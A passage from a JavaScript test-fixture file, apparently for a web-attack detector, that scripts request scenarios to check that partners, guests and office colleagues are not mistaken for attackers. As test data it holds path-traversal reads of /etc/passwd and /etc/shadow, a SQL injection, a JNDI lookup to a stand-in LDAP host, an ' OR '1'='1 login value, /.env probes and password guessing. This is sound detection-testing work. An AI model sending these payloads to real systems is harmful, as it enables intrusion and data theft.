    ["a partner beside a hunter that another copy caught", { ttl: 60, steps: [...often(3, THERE, { "user-agent": "axios/1.7", authorization: KEY }, "/api/partner/stock"), [5 * 60_000, "198.51.100.7", browsers(), "/api/products", "GET", null, []], [5 * 60_000, "198.51.100.7", browsers(), "/api/products", "GET", null, [programOf(THERE, CURL), addressOf(THERE)]], [0, THERE, CURL, "/api/customers"], [0, THERE, { "user-agent": "axios/1.7", authorization: KEY }, "/api/partner/stock"]] }],
    ["the same, by a copy that starts only then", { held: [programOf(THERE, CURL), addressOf(THERE)], steps: often(4, THERE, PARTNERS, "/api/partner/stock") }],
    ["a hunter that has just signed in there itself", { steps: [signsIn(THERE, PYTHON, "/login", signingIn("desk-by-the-window")), ...often(5, THERE, { ...PYTHON, authorization: "Bearer alma-1" }, "/api/orders"), [1000, THERE, PYTHON, "/.env"], [0, THERE, { ...PYTHON, authorization: "Bearer alma-1" }, "/api/orders"], [0, THERE, { ...CURL, authorization: "Bearer alma-1" }, "/api/orders"]] }],
    // With a program that PHP knows for a tool. Any other is somebody's app to it, and taken at its word (php/test/stories/given.php).
    ["a partner that hunts with its key", { steps: [...often(3, THERE, { ...PYTHON, authorization: KEY }, "/api/partner/stock"), [1000, THERE, { ...PYTHON, authorization: KEY }, `/api/partner/stock?id=${NO_NUMBER}`], [0, THERE, { ...PYTHON, authorization: KEY }, "/api/partner/stock"]] }],
    ["a key that somebody made up, where everybody is answered", { steps: [[0, "198.51.100.7", browsers(), "/api/products"], ...often(30, THERE, { ...CURL, authorization: "Bearer made-up" }, "/api/products"), [1000, THERE, { ...CURL, authorization: "Bearer made-up" }, "/.env"], [0, THERE, { ...CURL, authorization: "Bearer made-up" }, "/api/customers"], [0, THERE, CURL, "/api/customers"]] }],
    ...[30, 240].map((hours) => [`a partner with a key who reads every hour what everybody may, for ${hours} hours, and one of whose customers types a trick`, { says: saysOnly({ "*": PUBLIC_LIST }), steps: [...Array.from({ length: hours }, (_, hour) => [[HOUR, `198.51.100.${1 + (hour % 200)}`, browsers(), "/api/products?item=1"], [0, "52.10.20.70", { ...PYTHON, "x-api-key": "good-partner" }, `/api/products?item=${hour}`]]).flat(), ...often(4, "52.10.20.70", { ...PYTHON, "x-api-key": "good-partner" }, `/api/products?item=${NO_NUMBER}`), ...TRICKS.slice(1, 4).map((trick) => [0, "52.10.20.70", { ...PYTHON, "x-api-key": "good-partner" }, `/api/products?item=${inQuery(trick)}`]), [0, "52.10.20.70", CURL, "/api/products?item=1"], [20 * HOUR, "52.10.20.70", { ...PYTHON, "x-api-key": "good-partner" }, "/api/products?item=1"]] }]),
    ["a partner whose key nobody has heard of, and one odd word after fifty requests", { says: guarded, steps: [...Array.from({ length: 50 }, (_, at) => [60_000, "203.0.113.60", { ...PYTHON, "x-api-key": "good-partner" }, `/api/stock?item=${at}`]), [0, "203.0.113.60", { ...PYTHON, "x-api-key": "good-partner" }, `/api/stock?item=${NO_NUMBER}`], [20 * HOUR, "203.0.113.60", { ...PYTHON, "x-api-key": "good-partner" }, "/api/stock?item=1"]] }],

    // Whoever reads many records with a sign-in that is right.
    ...[["/oauth/token", "client_credentials"], ["/api/v2/oauth/token", "client_credentials"], ["/api/auth/refresh", "refresh_token"]].map(([address, grant]) => [`a system that fetches a token first: ${address}`, { says: guarded, steps: [STRANGER, [0, "52.10.20.70", { "user-agent": "axios/1.7.2", ...FORM_SENT }, address, "POST", `grant_type=${grant}&client_id=books&client_secret=s3`], ...ordersOf("52.10.20.70", { "user-agent": "axios/1.7.2", authorization: "Bearer good" }, 40, 1001)] }]),
    ["the program that keeps the books, where somebody signed in with a browser this morning", { says: guarded, steps: [STRANGER, signsIn("52.10.20.70", browsers()), [3 * HOUR, "52.10.20.70", { ...PYTHON, "x-api-key": "good-books" }, "/api/orders/1"], ...ordersOf("52.10.20.70", { ...PYTHON, "x-api-key": "good-books" }, 40, 1001)] }],
    ["a customer with fourteen orders, on a page that a front server makes that has another address every time", { says: guarded, steps: [STRANGER, ...Array.from({ length: 31 }, (_, at) => [signsIn(`52.10.${at + 1}.60`, FRONT), ...ordersOf(`52.10.${at + 1}.60`, { ...FRONT, cookie: `session=good-${at + 1}` }, at === 30 ? 14 : 3, 100 * (at + 1))]).flat()] }],
    ["one that signs in and reads one order after another, another program beside it, and a system there", { says: guarded, steps: [STRANGER, signsIn(THERE, PYTHON), ...ordersOf(THERE, { ...PYTHON, authorization: "Bearer good" }, 12, 1), ...ordersOf(THERE, { ...CURL, authorization: "Bearer good-too" }, 12, 101), ...ordersOf(THERE, { ...PYTHON, "x-api-key": "good-books" }, 12, 201)] }],

    // An app that nobody is signed in to: everybody of a mobile carrier, of a hospital or of a hotel comes from one address, with the same one.
    ["an app at an address that its owner shut, and Maria beside it", { says: guarded, doors: { knows: true, shut: ["/api/find-us"] }, steps: [[0, "198.51.100.200", browsers(), "/api/appointments"], [0, CARRIER, MARIA, "/api/appointments"], [0, CARRIER, HEALTH, "/api/find-us"], [0, CARRIER, MARIA, "/api/appointments"], [0, CARRIER, { ...MARIA, ...JSON_SENT }, "/api/appointments", "POST", '{"day":"2026-12-28"}'], [0, CARRIER, HEALTH, "/api/find-us"]] }],
    ["the same app, with which somebody hunts there", { says: guarded, steps: [[0, "198.51.100.200", browsers(), "/api/appointments"], [0, CARRIER, MARIA, "/api/appointments"], [1000, CARRIER, HEALTH, `/api/find-us?id=${NO_NUMBER}`], [0, CARRIER, HEALTH, "/api/find-us"], [0, CARRIER, MARIA, "/api/appointments"], [0, CARRIER, { ...MARIA, ...JSON_SENT }, "/api/appointments", "POST", '{"day":"2026-12-28"}'], [HOUR, CARRIER, MARIA, "/api/appointments"], [0, CARRIER, MARIA, "/api/find-us"], [0, CARRIER, HEALTH, "/api/find-us"]] }],
    ["a new front server that asks for a list once, and then for Maria", { says: guarded, steps: [[48 * HOUR, "198.51.100.200", browsers(), "/api/appointments"], [0, "52.10.20.80", { ...FRONT, cookie: "session=good-maria" }, "/api/appointments"], [0, "52.10.20.80", FRONT, "/api/find-us"], [0, "52.10.20.80", { ...FRONT, cookie: "session=good-maria", ...JSON_SENT }, "/api/appointments", "POST", '{"day":"2026-12-28"}']] }],

    // Somebody who bought as a guest, where everybody else who comes by that address is signed in, for days. Whoever is not is turned away, but for this shop forgets to ask once it is asked for something by a name.
    ...[
        ["a mail address", "email=ana@mail.net"], ["a mail address, as browsers write it", "email=ANA%40mail.net"], ["a postal code", "zip=28001"], ["a telephone number", "phone=%2B34%20600%20111%20222"], ["one without the country", "tel=600111222"], ["one with points in it", "tel=600.111.222"], ["one in brackets", "tel=(600)+111-222"], ["a surname", "lastName=Ruiz"],
        ["a first name", "firstName=Ana"], ["another mail address", "email=luis@mail.net"], ["another postal code", "zip=28002"], ["a piece of one", "cp=280"], ["half a number", "tel=111222"], ["the number of the order", "id=1041"], ["what was ordered", "q=espresso"],
    ].map(([what, asked]) => [`a guest who asks for an order with ${what}`, { says: ordersOfAna(ANAS), steps: [STRANGER, ...signedInFor(2, "/api/orders/7"), [0, "198.51.100.50", browsers(), `/api/orders/1041?${asked}`], [0, "203.0.113.9", CURL, `/api/orders/1041?${asked}`], [0, "198.51.100.51", browsers(), "/api/orders/1041?id=1041"]] }]),
    ["a guest who asks with what they send, and whom the owner's word does not keep from it", { says: ordersOfAna(ANAS), doors: { knows: true, shut: ["/api/orders/find"] }, steps: ['{"email":"ana@mail.net","number":1041}', '{"number":1041}'].map((body) => [0, "198.51.100.50", browsers(JSON_SENT), "/api/orders/find", "POST", body]).concat([[0, "198.51.100.50", browsers(FORM_SENT), "/api/orders/find", "POST", "email=ana%40mail.net&phone=%2B34+600+111+222"]]) }],
    ["a present, which goes to somebody else", { says: ordersOfAna({ ...ANAS, recipient: { name: "Luis Vega", phone: "600999888" } }), steps: [STRANGER, ...signedInFor(2, "/api/orders/7"), [0, "198.51.100.50", browsers(), "/api/orders/1041?email=ana@mail.net"]] }],
    ["an order with more people in it than have to do with one", { says: ordersOfAna({ ...ANAS, others: [1, 2, 3, 4].map((at) => ({ phone: `60099988${at}` })) }), steps: [STRANGER, ...signedInFor(2, "/api/orders/7"), [0, "198.51.100.50", browsers(), "/api/orders/1041?email=ana@mail.net"]] }],
    ["whoever names themselves is given no list of all", { says: ordersOfAna([ANAS, ...Array.from({ length: 12 }, (_, at) => ({ ...ANAS, id: 1042 + at, email: `c${at}@mail.net`, phone: `+34 600 111 ${300 + at}` }))]), steps: [STRANGER, ...signedInFor(2, "/api/orders/7"), [0, "198.51.100.50", browsers(), "/api/orders/1041?email=ana@mail.net"]] }],

    // Whose an address is takes a day to know. And where others are turned back one after the other, also one a day, it was not only theirs.
    ["three who are signed in were the first to come by a list, a moment ago", { says: listOfClinics, steps: [[0, "198.51.100.9", browsers(), "/api/find-us"], ...signedInFor(1, "/api/find-us"), ...[1, 2, 3, 4].map((at) => [HOUR, `198.52.0.${at}`, browsers(), "/api/find-us?city=Madrid"])] }],
    ["a small website, where one newcomer comes a day to a list that only customers looked at until then", { says: listOfClinics, steps: [[0, "198.51.100.9", browsers(), "/api/find-us"], ...Array.from({ length: 12 }, (_, day) => [...signedInFor(1, "/api/find-us", day), ...(day < 2 ? [] : [[HOUR, `198.52.${day}.9`, browsers(), "/api/find-us?city=Madrid"]]), [23 * HOUR, "198.51.100.9", CURL, "/api/products"]]).flat(), [0, "203.0.113.9", CURL, "/api/find-us?city=Madrid"]] }],
    ["the same three newcomers again and again are no three more", { says: listOfClinics, steps: [[0, "198.51.100.9", browsers(), "/api/find-us"], ...signedInFor(2, "/api/find-us"), ...Array(4).fill([1, 2]).flat().map((at) => [HOUR, `198.52.0.${at}`, browsers(), "/api/find-us?city=Madrid"]), [0, "198.52.0.3", browsers(), "/api/find-us?city=Madrid"], [0, "198.52.0.1", browsers(), "/api/find-us?city=Madrid"]] }],
    ["not where its owner shut it", { says: listOfClinics, doors: { knows: true, shut: ["/api/find-us"] }, steps: Array.from({ length: 9 }, (_, at) => [HOUR, `198.52.0.${at}`, browsers(), "/api/find-us?city=Madrid"]) }],
    ["people in their browsers hour after hour, behind a server that hides who comes, at a list that something hunted for", { says: saysOnly({ "/api/customers": PEOPLE }), front: "0", doors: { knows: true, leaky: ["/api/customers"], guarded: ["/api/customers"] }, steps: [0, 0, HOUR, 0, HOUR, 0, 0, HOUR].map((later) => [later, "10.0.0.5", browsers(), "/api/customers"]) }],

    // One thing that looks like a trick, from a person in a browser.
    ["a link that somebody was sent, to a page that asks for its data with the same words, and tells a counter where she is", { says: saysOnly({ "*": [] }), steps: [[0, "198.51.100.7", { ...says("none", "document"), cookie: "session=good" }, TRICKY[0]], [0, "198.51.100.7", browsers({ cookie: "session=good" }), `/api/products?item=${NO_NUMBER}`], [0, "198.51.100.7", browsers({ cookie: "session=good" }), `/collect?en=page_view&dl=${inQuery(`https://shop.acme-store.com${TRICKY[0]}`)}`], [0, "198.51.100.7", page, "/account"]] }],
    ["a filter, on three pages of what it found", { says: saysOnly({ "*": [] }), steps: [...TRICKY.map((at) => [0, "198.51.100.7", page, at]), [0, "198.51.100.7", page, "/account"]] }],
    ["three different ones", { says: saysOnly({ "*": [] }), steps: [...TRICKS.slice(0, 3).map((trick) => [0, "198.51.100.7", page, `/shop?item=${inQuery(trick)}`]), [0, "198.51.100.7", page, "/account"], [HOUR + 1000, "198.51.100.7", page, "/account"]] }],
    ["what a payment service passes on, three times, and then an order that was paid", { says: saysOnly({ "*": [] }), steps: [...TRICKS.slice(0, 4).map((email) => [0, "198.51.100.170", { "user-agent": "Stripe/1.0", ...JSON_SENT }, "/api/webhooks/pay", "POST", JSON.stringify({ id: 1, email })]), [0, "198.51.100.170", { "user-agent": "Stripe/1.0", ...JSON_SENT }, "/api/webhooks/pay", "POST", '{"id":1,"email":"ana@mail.net"}'], [0, "198.51.100.170", { "user-agent": "Stripe/1.0" }, "/api/products"]] }],
]);
// ---- a shop that hands out another session at every sign-in, as a cookie or as a token: whoever is held is held by that, from any address

/** What the shop hands out to somebody the first time, the second, and so on. */
const sessionOf = (who, time = 0, as = "cookie") => (as === "jwt" ? JWT({ sub: `${who}-1`, time, ...AN_HOUR }) : Buffer.from(sha256(`session ${time} of ${who}`)).toString("base64url").slice(0, 40));
const HERS_ARE_RIGHT = new Set(["ana", "ben", "cleo", "dora", "eve", "f", "g", "h", "service"].flatMap((who) => Array.from({ length: 70 }, (_, time) => ["cookie", "jwt"].map((as) => sessionOf(who, time, as))).flat()));
const INVOICE = (number) => JSON.stringify({ number, email: `c${number}@mail.net` });
function saysSessions(method, target, headers, body) {
    // Whoever asks says what else the website hands out with its answer: whatever it is, it is to be the same in both languages.
    const more = (headers["x-hands"] ?? "").split("|").filter((pair) => pair !== "").map((pair) => `${pair}; Path=/; HttpOnly`);
    const shown = [(headers.authorization ?? "").replace("Bearer ", ""), ...(headers.cookie ?? "").split("; ").map((pair) => pair.slice(pair.indexOf("=") + 1))];
    const isIn = shown.some((one) => HERS_ARE_RIGHT.has(one)) || headers["cf-access-jwt-assertion"] !== undefined;
    if (target === "/api/login" && method === "POST" && body !== null) {
        const { email, password, time = 0, as = "cookie" } = JSON.parse(body);
        const session = sessionOf((email ?? "nobody").trim().toLowerCase().split("@")[0], time, as);
        // Many a website says in another way than by its status that a password was wrong: with the page that it was typed on, or by sending its visitor back there.
        const [status = 0, type = "", to = ""] = (headers["x-says"] ?? "").split("|");
        if (status > 0) return [Number(status), type, status === "204" ? null : "<h1>The shop</h1>", false, [`sid=${session}; Path=/; HttpOnly`], to];
        if (password !== "right") return [401, "application/json", '{"error":"Wrong."}'];
        // "kept": whoever signs in goes on with the number that they have.
        return as === "cookie" || as === "kept" ? [200, "application/json", '{"ok":true}', false, [...(as === "kept" ? [] : [`sid=${session}; Path=/; HttpOnly`]), ...more]] : [200, "application/json", JSON.stringify({ token: session }), false, more];
    }
    // Whoever comes back from signing in at somebody else's website, with what proves it in the address or in a form.
    const back = /^\/(auth\/callback|saml\/acs|verify|start)(?:\?code=|$)(?:right-of-(\w+))?/.exec(target);
    if (back !== null) {
        const [, there, who = /right-of-(\w+)/.exec(body ?? "")?.[1]] = back;
        // Many a website is one page: whoever comes back to it is sent on to it, without what proved it.
        return who === undefined ? [400, "text/html", "<h1>Try again.</h1>"] : [302, "", null, false, [`sid=${sessionOf(who)}; Path=/; HttpOnly`], there === "start" ? "/start" : "/account"];
    }
    if (target === "/api/token" && method === "POST") return isIn ? [200, "application/json", JSON.stringify({ token: sessionOf(JSON.parse(body).for) })] : [401, "application/json", "{}"];
    const invoice = /^\/api\/invoices\/(\d+)$/.exec(target)?.[1];
    if (invoice !== undefined || target === "/api/orders") return isIn ? [200, "application/json", INVOICE(invoice ?? 1), false, more] : [401, "application/json", '{"error":"Sign in first."}'];
    return target.endsWith("-gone") || hunt.isNamedByDigest(target) || target.startsWith("/api/files/") ? [404, "application/json", '{"error":"There is no such thing."}'] : [200, "text/html", "<h1>The shop</h1>", false, more];
}
const showsIt = (who, time = 0, as = "cookie") => (as === "cookie" ? { cookie: `sid=${sessionOf(who, time)}` } : { authorization: `Bearer ${sessionOf(who, time, as === "jwt" ? "jwt" : "cookie")}` });
const inFrom = (later, from, looks, who, time = 0, as = "cookie", email = `${who}@mail.net`) => [later, from, { ...looks, ...JSON_SENT }, "/api/login", "POST", JSON.stringify({ email, password: "right", time, ...(as === "cookie" ? {} : { as }) })];
const [TOOL_, CHROME_, OWN_HOME, THEIR_OFFICE] = [{ "user-agent": "python-requests/2.32" }, browsers(), "198.51.100.20", "198.51.100.30"];
const APP_LOOKS = { "user-agent": "ShopApp/4.2 (iOS)" };
const roams = (at) => `203.0.${100 + Math.floor(at / 200)}.${1 + (at % 200)}`;
const CLIMBS = ["/x?file=..%2F..%2F..%2Fetc%2Fpasswd", "/x?id=1+union+select+1,2,3--", "/x?u=%24%7Bjndi:ldap://x.example/a%7D"];
// The website is known to turn strangers away there, and that it hands out another cookie each time.
const [ASKED_BEFORE, SEEN_BEFORE] = [[1000, "198.51.100.9", CHROME_, "/api/orders"], ["ben", "cleo", "dora"].map((who, at) => inFrom(1000, `198.51.101.${1 + at}`, CHROME_, who))];
const readsOn = (looks, shown, many = 16, first = 0) => Array.from({ length: many }, (_, at) => [1000, roams(first + at), { ...looks, ...(typeof shown === "function" ? shown(at) : shown) }, `/api/invoices/${3001 + at}`]);
const SPELLED = ["eve@mail.net", "EVE@mail.net", " eve@mail.net", "Eve@Mail.Net "];
/** Whoever comes with some cookies, and what the website is to hand out along with its answer. */
const withThese = (looks, cookies, hands = []) => ({ ...looks, ...(cookies.length === 0 ? {} : { cookie: cookies.join("; ") }), ...(hands.length === 0 ? {} : { "x-hands": hands.join("|") }) });
const signs = (later, from, looks, who, { shows = [], hands = [], time = 0, as = "cookie", email = `${who}@mail.net` } = {}) => [later, from, { ...withThese(looks, shows, hands), ...JSON_SENT }, "/api/login", "POST", JSON.stringify({ email, password: "right", time, ...(as === "cookie" ? {} : { as }) })];
const sid = (who, time = 0) => `sid=${sessionOf(who, time)}`;
const other = (name, which) => `${name}=${sha256(`${name} ${which}`)}`;
/** Each of some people looks at their orders, or sends something, from wherever they are. */
const looksIn = (...all) => all.flatMap(([from, looks, cookies]) => [[1000, from, withThese(looks, cookies), "/api/orders"], [0, from, { ...withThese(looks, cookies), ...JSON_SENT }, "/api/contact", "POST", '{"text":"Hello"}']]);
const huntsFrom = (from, looks, cookies) => CLIMBS.map((climbs, at) => [1000, typeof from === "function" ? from(at) : from, withThese(looks, cookies), climbs]);
const FIREFOX_ = { ...CHROME_, "user-agent": "Mozilla/5.0 (Windows NT 10.0; rv:145.0) Gecko/20100101 Firefox/145.0" };
const [KEY_OF_ALL, CHOICE] = [sha256("the key of the page"), other("_choices", "agreed")];
const guesses = (later, from, looks, many, first = 0) => Array.from({ length: many }, (_, at) => [later, from, { ...looks, ...JSON_SENT }, "/api/login", "POST", JSON.stringify({ email: "luis@mail.net", password: `guess-${first + at}` })]);
/** Somebody is caught in an office, with what they were signed in with. */
const CAUGHT_THERE = [ASKED_BEFORE, ...SEEN_BEFORE, signs(1000, THEIR_OFFICE, CHROME_, "eve"), ...huntsFrom(THEIR_OFFICE, CHROME_, [sid("eve")])];
const FOURTEEN = Array.from({ length: 14 }, (_, at) => [["ana", "ben", "cleo", "dora"][at % 4], 7 + at]);
/** Somebody comes back from where they signed in: with what proves it in the address, in a form that the other website has their browser send, by a link in a mail, and to a page of any name. */
const COMES_BY = [
    (later, from, who) => [later, from, says("cross-site", "document"), `/auth/callback?code=right-of-${who}&state=x`],
    (later, from, who) => [later, from, { ...says("cross-site", "document"), ...FORM_SENT }, "/saml/acs", "POST", `SAMLResponse=right-of-${who}&RelayState=x`],
    (later, from, who) => [later, from, says("none", "document"), `/verify?code=right-of-${who}`],
    (later, from, who) => [later, from, says("cross-site", "document"), `/start?code=right-of-${who}&state=Wd3Yb8Nc`],
];
/** A colleague of theirs with the very same browser, who signs in only then (plugin/test/follow.test.ts). */
const SIGNS_IN_LATER = [
    ["is let off, and nobody else is", [
        ...CAUGHT_THERE, [1000, THEIR_OFFICE, CHROME_, "/x"], ...guesses(1000, THEIR_OFFICE, CHROME_, 1), signs(1000, THEIR_OFFICE, CHROME_, "ana"), ...looksIn([THEIR_OFFICE, CHROME_, [sid("ana")]], [THEIR_OFFICE, CHROME_, []], [THEIR_OFFICE, CHROME_, [sid("eve")]], [roams(5), FIREFOX_, [sid("ana")]]),
        [1000, THEIR_OFFICE, withThese(CHROME_, [sid("ana")]), CLIMBS[1]], [1000, THEIR_OFFICE, withThese(CHROME_, [sid("ana")]), CLIMBS[2]], ...looksIn([THEIR_OFFICE, CHROME_, [sid("ana")]]), [1000, THEIR_OFFICE, withThese(CHROME_, [sid("ana")]), CLIMBS[0]], ...looksIn([THEIR_OFFICE, CHROME_, [sid("ana")]], [roams(5), FIREFOX_, [sid("ana")]]),
        signs(1000, THEIR_OFFICE, CHROME_, "ben", { time: 7 }), [HOUR + 1000, THEIR_OFFICE, CHROME_, "/x"], signs(1000, THEIR_OFFICE, CHROME_, "ben", { time: 7 }), ...looksIn([THEIR_OFFICE, CHROME_, [sid("ben", 7)]]),
    ]],
    ["has three tries in an hour", [...CAUGHT_THERE, ...guesses(1000, THEIR_OFFICE, CHROME_, 4), signs(1000, THEIR_OFFICE, CHROME_, "ana"), signs(3_600_000, THEIR_OFFICE, CHROME_, "ana"), ...looksIn([THEIR_OFFICE, CHROME_, [sid("ana")]])]],
    ["signs in with a form on another website of theirs", [...CAUGHT_THERE, signs(1000, THEIR_OFFICE, says("cross-site", "document"), "ana"), ...looksIn([THEIR_OFFICE, CHROME_, [sid("ana")]], [THEIR_OFFICE, CHROME_, [sid("eve")]])]],
    // A company with the very same browser on every computer, on a morning.
    ["is one of fourteen, and each of them signs in after the other", [...CAUGHT_THERE, ...FOURTEEN.flatMap(([who, time]) => [signs(20_000, THEIR_OFFICE, CHROME_, who, { time }), ...looksIn([THEIR_OFFICE, CHROME_, [sid(who, time)]])]), ...looksIn([THEIR_OFFICE, CHROME_, [sid("eve")]], [THEIR_OFFICE, CHROME_, []])]],
    ["mistypes their password twice, and so does the next one", [...CAUGHT_THERE, ...FOURTEEN.slice(0, 5).flatMap(([who, time]) => [...guesses(5000, THEIR_OFFICE, CHROME_, 2, 10 * time), signs(5000, THEIR_OFFICE, CHROME_, who, { time }), ...looksIn([THEIR_OFFICE, CHROME_, [sid(who, time)]])])]],
    ["is beside somebody who guesses passwords, with a login of their own to put in between", [...CAUGHT_THERE, ...Array.from({ length: 60 }, (_, at) => [...guesses(10_000, THEIR_OFFICE, CHROME_, 2, 2 * at), signs(10_000, THEIR_OFFICE, CHROME_, "eve", { time: 1 + at })]).flat(), signs(1000, THEIR_OFFICE, CHROME_, "ana")]],
    ["comes back from signing in at somebody else's website, which only helps where the next page is known to be theirs", [
        ...CAUGHT_THERE, ...COMES_BY.flatMap((comes) => [comes(1000, THEIR_OFFICE, "ana"), ...looksIn([THEIR_OFFICE, CHROME_, [sid("ana")]])]),
    ]],
    ["has none where somebody guessed passwords", [ASKED_BEFORE, ...SEEN_BEFORE, ...guesses(1000, THEIR_OFFICE, CHROME_, 30), signs(1000, THEIR_OFFICE, CHROME_, "ana"), ...huntsFrom(THEIR_OFFICE, CHROME_, []), signs(1000, THEIR_OFFICE, CHROME_, "ana"), [3_000_000, THEIR_OFFICE, CHROME_, "/x"], ...huntsFrom(THEIR_OFFICE, CHROME_, []), signs(900_000, THEIR_OFFICE, CHROME_, "ana")]],
    ["had signed in before whoever did it did so once more, and stays in", [
        ...CAUGHT_THERE, signs(1000, THEIR_OFFICE, CHROME_, "ana"), signs(1000, THEIR_OFFICE, CHROME_, "eve", { time: 3 }), ...huntsFrom(THEIR_OFFICE, CHROME_, [sid("eve", 3)]), ...looksIn([THEIR_OFFICE, CHROME_, [sid("eve", 3)]], [THEIR_OFFICE, CHROME_, [sid("ana")]]), signs(1000, THEIR_OFFICE, CHROME_, "ben", { time: 7 }),
        signs(1000, roams(6), APP_LOOKS, "cleo", { time: 7 }), ...looksIn([THEIR_OFFICE, CHROME_, [sid("cleo", 7)]]),
    ]],
    ["had signed in at home since", [...CAUGHT_THERE, signs(1000, roams(6), APP_LOOKS, "cleo", { time: 7 }), ...looksIn([THEIR_OFFICE, CHROME_, [sid("cleo", 7)]])]],
    ["shows the number that they have as a visitor, or that the one who did it has", [
        ASKED_BEFORE, ...[1, 2, 3, 4].map((nth) => [1000, `198.51.104.${nth}`, withThese(FIREFOX_, [], [other("visit", nth)]), "/"]), ...["eve", "ana"].map((who) => [1000, THEIR_OFFICE, withThese(CHROME_, [], [other("visit", who)]), "/"]), ...huntsFrom(THEIR_OFFICE, CHROME_, [other("visit", "eve")]),
        ...["eve", "ana"].map((who) => signs(1000, THEIR_OFFICE, CHROME_, who, { shows: [other("visit", who)] })), ...looksIn([THEIR_OFFICE, CHROME_, [other("visit", "ana"), sid("ana")]], [THEIR_OFFICE, CHROME_, [other("visit", "eve")]]),
    ]],
    ["shows what the other one had, or a mark, or is a program, or sends something else", [
        ...CAUGHT_THERE, signs(1000, THEIR_OFFICE, CHROME_, "ana", { shows: [sid("eve")] }), [1000, THEIR_OFFICE, withThese(CHROME_, [sid("eve")]), "/x?file=..%2F..%2F..%2Fetc%2Fshadow"], (marks) => signs(1000, THEIR_OFFICE, CHROME_, "ana", { shows: marks.slice(-1) }), signs(1000, THEIR_OFFICE, { "user-agent": CHROME_["user-agent"] }, "ana"),
        [1000, THEIR_OFFICE, { ...CHROME_, ...JSON_SENT }, "/api/login", "POST", JSON.stringify({ email: "ana@mail.net", password: "right", remember: "' OR '1'='1" })], [1000, THEIR_OFFICE, { ...CHROME_, ...JSON_SENT }, "/api/contact", "POST", '{"email":"ana@mail.net","password":"right"}'],
    ]],
    ...[["200|text/html; charset=utf-8|", "the page again"], ["302||/login?error=1", "back to where it was typed"], ["302||https://shop.example.com/en/login", "back there, by its whole name"], ["302||?again=1", "to the same address"], ["302||/account", "on to the account"], ["303||https://shop.example.com/", "to the front page"], ["200|application/json|", "a word"], ["204||", "nothing"]]
        .map(([answer, what]) => [`is answered with ${what}`, [...CAUGHT_THERE, signs(1000, THEIR_OFFICE, { ...CHROME_, "x-says": answer }, "ana"), ...looksIn([THEIR_OFFICE, CHROME_, [sid("ana")]])]]),
    ["goes on with the number that they have had since they came, or is handed another one with every answer", [
        ASKED_BEFORE, ...SEEN_BEFORE, ...[1, 2, 3, 4].map((nth) => [1000, `198.51.103.${nth}`, withThese(FIREFOX_, [], [sid("guest", nth)]), "/"]), [1000, THEIR_OFFICE, withThese(CHROME_, [], [sid("eve")]), "/"], [0, THEIR_OFFICE, withThese(CHROME_, [], [sid("ana")]), "/"], signs(1000, THEIR_OFFICE, CHROME_, "eve", { as: "kept", shows: [sid("eve")] }), ...huntsFrom(THEIR_OFFICE, CHROME_, [sid("eve")]),
        signs(1000, THEIR_OFFICE, CHROME_, "ana", { as: "kept", shows: [sid("ana")] }), ...looksIn([THEIR_OFFICE, CHROME_, [sid("ana")]], [THEIR_OFFICE, CHROME_, [sid("eve")]]), signs(1000, THEIR_OFFICE, CHROME_, "ben", { time: 9 }), [61_000, THEIR_OFFICE, withThese(CHROME_, [sid("ben", 9)], [sid("ben", 10)]), "/api/orders"], ...looksIn([THEIR_OFFICE, CHROME_, [sid("ben", 10)]]),
    ]],
];
/** Programs that keep things by their digest, and ask for each before it is made, with nothing that says who they are. And what guesses beside that. */
const BY_DIGEST = [
    ...[["docker/27.3.1", (at) => `/v2/shop/web/blobs/sha256:${sha256(`layer ${at}`)}`, "HEAD"], ["curl/8.7 Nix/2.24", (at) => `/${sha256(`nix ${at}`).replace(/e/g, "z").slice(0, 32)}.narinfo`, "GET"], ["Gradle/8.10", (at) => `/cache/${sha256(`gradle ${at}`).slice(0, 32)}`, "GET"], ["Go-http-client/2.0", (at) => `/backup/data/${sha256(`restic ${at}`)}`, "HEAD"]]
        .map(([name, at, method]) => [`"${name}" asks for forty things by their digest, and then for some by words`, [
            ...Array.from({ length: 40 }, (_, nth) => [1000, "203.0.113.150", { "user-agent": name }, `${at(nth)}`, method]), ...Array.from({ length: 18 }, (_, nth) => [1000, "203.0.113.150", { "user-agent": name }, `/api/${word(nth)}-gone`]), [1000, "203.0.113.150", { "user-agent": name }, "/x"],
        ]]),
    ["a front end that is asked for files by numbers that were drawn, beside what it is given", [...Array.from({ length: 30 }, (_, nth) => [1000, "203.0.113.151", { "user-agent": "axios/1.7" }, nth % 3 === 0 ? "/x" : `/api/files/${A_UUID.replace(/^.{8}/, sha256(`file ${nth}`).slice(0, 8))}`]), [1000, "203.0.113.151", { "user-agent": "axios/1.7" }, "/x"]]],
    ["numbers that look drawn, and count up", [...Array.from({ length: 14 }, (_, nth) => [1000, "203.0.113.152", { "user-agent": "curl/8.7" }, `/api/files/00000000-0000-0000-0000-${String(nth).padStart(12, "0")}`]), [1000, "203.0.113.152", { "user-agent": "curl/8.7" }, "/x"]]],
];
/** People who did nothing, beside or after somebody who did (plugin/test/beside.test.ts). */
const PEOPLE_BESIDE = [
    ...BY_DIGEST,
    ...SIGNS_IN_LATER.map(([what, steps]) => [`a colleague who ${what}`, steps]),
    ...[[], [other("company", "f")]].flatMap((stays) => [[TOOL_, roams(70)], [CHROME_, THEIR_OFFICE]].map(([looks, from], at) => [`a company's cookie that comes with the session, and ${stays.length === 0 ? "nobody signs in twice" : "is said once more when somebody signs in anew"} (${at})`, [
        ASKED_BEFORE, ...["f", "g", "h"].map((which, nth) => signs(1000, `198.51.102.${nth}`, CHROME_, which, { hands: [other("company", which)] })), ...(stays.length === 0 ? [] : [signs(1000, "198.51.102.0", CHROME_, "f", { time: 1, shows: [sid("f"), ...stays], hands: stays })]),
        signs(1000, from, looks, "eve", { hands: [other("company", "acme")] }), ...looksIn([from, looks, [sid("eve"), other("company", "acme")]], [OWN_HOME, CHROME_, [sid("ana"), other("company", "acme")]]), ...huntsFrom(from, looks, [other("company", "acme"), sid("eve")]),
        ...looksIn([OWN_HOME, CHROME_, [sid("ana"), other("company", "acme")]], [roams(71), FIREFOX_, [other("company", "acme")]], [roams(72), APP_LOOKS, [other("company", "acme"), sid("eve")]], [roams(73), APP_LOOKS, [sid("eve"), other("company", "made up")]], [from, looks, [sid("eve")]]),
    ]])),
    ...[["a cookie for the device", [other("device", "of ana")], "cookie"], ["a number that stays when somebody signs in", [], "kept"]].map(([what, hands, as]) => [`somebody who signs in anew, with ${what}`, [
